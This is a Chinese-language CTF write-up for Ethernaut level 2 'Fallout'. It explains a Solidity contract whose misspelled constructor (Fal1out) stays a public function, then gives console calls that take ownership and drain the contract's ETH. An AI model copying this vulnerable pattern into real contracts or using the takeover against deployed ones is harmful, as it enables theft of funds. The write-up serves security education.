---
title: "CTF 2 Fallout"
---

# CTF 2 Fallout

在 Solidity 0.4.22 以前，合約的建構子是用「與合約同名的函式」來宣告，只要函式名稱拼錯一個字，原本只會在部署時執行一次的初始化程式，就會變成任何人都能呼叫的公開函式。本關就是利用建構子名稱拼錯的漏洞，直接呼叫這個函式來奪取合約的擁有權。

題目位置: [https://ethernaut.openzeppelin.com/level/2](https://ethernaut.openzeppelin.com/level/2)

---

## 題目說明

取得這份合約的擁有權，讓自己成為合約的 owner 即可過關。

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

import "openzeppelin-contracts-06/math/SafeMath.sol";

contract Fallout {
    using SafeMath for uint256;

    mapping(address => uint256) allocations;
    address payable public owner;

    /* constructor */
    function Fal1out() public payable {
        owner = msg.sender;
        allocations[owner] = msg.value;
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "caller is not the owner");
        _;
    }

    function allocate() public payable {
        allocations[msg.sender] = allocations[msg.sender].add(msg.value);
    }

    function sendAllocation(address payable allocator) public {
        require(allocations[allocator] > 0);
        allocator.transfer(allocations[allocator]);
    }

    function collectAllocations() public onlyOwner {
        msg.sender.transfer(address(this).balance);
    }

    function allocatorBalance(address allocator) public view returns (uint256) {
        return allocations[allocator];
    }
}
```

## 代碼解說

### 1. 版本宣告與狀態變數

```solidity
pragma solidity ^0.6.0;

import "openzeppelin-contracts-06/math/SafeMath.sol";

contract Fallout {
    using SafeMath for uint256;

    mapping(address => uint256) allocations;
    address payable public owner;
```

- `pragma solidity ^0.6.0`：合約使用 0.6.x 版本編譯，這個版本的建構子必須用 `constructor` 關鍵字宣告。
- `using SafeMath for uint256`：讓 `uint256` 可以使用 `.add()` 等安全運算，避免 0.8.0 以前版本的整數溢位問題。
- `allocations`：記錄每個地址存入合約的金額，單位為 wei。
- `owner`：合約的擁有者，型別為 `address payable`，可以接收 ETH。

### 2. 建構子 (Constructor)

```solidity
/* constructor */
function Fal1out() public payable {
    owner = msg.sender;
    allocations[owner] = msg.value;
}
```

- 註解標示為 `constructor`，作者原本的用意是在部署時把部署者設為 `owner`，並記錄部署時附帶的 ETH。
- 函式名稱是 `Fal1out`（數字 `1`），與合約名稱 `Fallout`（字母 `l`）不同，因此它並不是建構子，而是一個 `public` 的一般函式。
- 由於真正的建構子不存在，部署時沒有任何程式設定 `owner`，`owner` 會維持預設值 `0x0000…0000`。

### 3. 權限控制 (onlyOwner)

```solidity
modifier onlyOwner() {
    require(msg.sender == owner, "caller is not the owner");
    _;
}

function collectAllocations() public onlyOwner {
    msg.sender.transfer(address(this).balance);
}
```

- `onlyOwner` 會檢查呼叫者是否為 `owner`，不是的話交易就會 revert。
- `collectAllocations()` 只有 owner 能呼叫，會把合約內所有的 ETH 轉給呼叫者，是整份合約權限最大的函式。

### 4. 存款與查詢功能 (allocate / sendAllocation / allocatorBalance)

```solidity
function allocate() public payable {
    allocations[msg.sender] = allocations[msg.sender].add(msg.value);
}

function sendAllocation(address payable allocator) public {
    require(allocations[allocator] > 0);
    allocator.transfer(allocations[allocator]);
}

function allocatorBalance(address allocator) public view returns (uint256) {
    return allocations[allocator];
}
```

- `allocate()`：把呼叫時附帶的 ETH 累加到呼叫者的 `allocations`。
- `sendAllocation()`：把指定地址的 allocation 轉回給該地址。
- `allocatorBalance()`：查詢指定地址在合約內的 allocation。

### 合約互動

在關卡頁面按 `F12` 開啟 Console，先查看合約目前的 owner、自己的 allocation 與合約持有的 ETH。

```
> await contract.owner()
'0x0000000000000000000000000000000000000000'
> (await contract.allocatorBalance(player)).toString()
'0'
> await getBalance(contract.address)
'0'
```

## 漏洞分析

這份合約的漏洞在於建構子名稱拼錯。在 Solidity 0.4.22 以前，編譯器會把「與合約同名的函式」當成建構子，只在部署時執行一次，部署完成後就無法再被呼叫。本關的合約名稱是 `Fallout`，函式名稱卻是 `Fal1out`，兩者只差在第四個字元一個是字母 `l`、一個是數字 `1`，肉眼很難分辨，但對編譯器來說就是兩個完全不同的名字。因此 `Fal1out()` 不會被當成建構子，編譯時也不會出現任何錯誤，它只是一個普通的 `public` 函式。

從合約互動的結果也可以看出這一點：部署之後 `owner` 是 `0x0000…0000`，代表部署時根本沒有執行任何設定 `owner` 的程式。而 `Fal1out()` 一直留在合約上，任何人在任何時候呼叫它，都會執行 `owner = msg.sender`，把自己設成 owner。取得 owner 之後，就能通過 `onlyOwner` 的檢查呼叫 `collectAllocations()`，把所有使用者存在合約裡的 ETH 一次領走。

這類漏洞在真實世界也發生過。Rubixi 合約在改名時，建構子的函式名稱沒有跟著修改，結果原本的初始化函式變成任何人都能呼叫，讓攻擊者奪取了合約的擁有權並取走資金。為了避免這種錯誤，Solidity 從 0.4.22 開始提供 `constructor` 關鍵字，到了 0.5.0 之後更規定只能使用 `constructor` 宣告建構子。這份合約正確的寫法應該是：

```solidity
constructor() public payable {
    owner = msg.sender;
    allocations[owner] = msg.value;
}
```

## 解題思路

這關的目標是成為 owner，因此先找出合約中會修改 `owner` 的地方。整份合約只有 `Fal1out()` 有寫入 `owner = msg.sender`，`onlyOwner` 只是讀取 `owner` 進行比對，不會改變它的值。`Fal1out()` 上方的註解標示為 `/* constructor */`，但比對名稱後可以發現，合約名稱是 `Fallout`，函式名稱是 `Fal1out`，第四個字元是數字 `1` 而不是字母 `l`，因此這個函式不是建構子，而是一般函式；加上合約版本為 `^0.6.0`，這個版本的建構子必須使用 `constructor` 關鍵字宣告，也可以確認 `Fal1out()` 不會被當成建構子。接著檢查它的存取限制，`Fal1out()` 的可見性是 `public`，而且沒有套用 `onlyOwner` 等修飾子，代表任何地址都可以在部署後呼叫它。綜合以上，只要由自己的地址呼叫 `Fal1out()`，`msg.sender` 就會被寫入 `owner`，達成本關目標。

## 解題方法

1. 呼叫 `Fal1out()`，把自己設成 owner（不需要附 ETH）：

   ```js
   await contract.Fal1out()
   ```

2. 確認 owner 已經是自己：

   ```js
   (await contract.owner()) === player
   // true
   ```

3. （選擇性）把合約裡的 ETH 領走：

   ```js
   await contract.collectAllocations()
   ```

4. 回到關卡頁面按 **Submit instance**，完成本關。
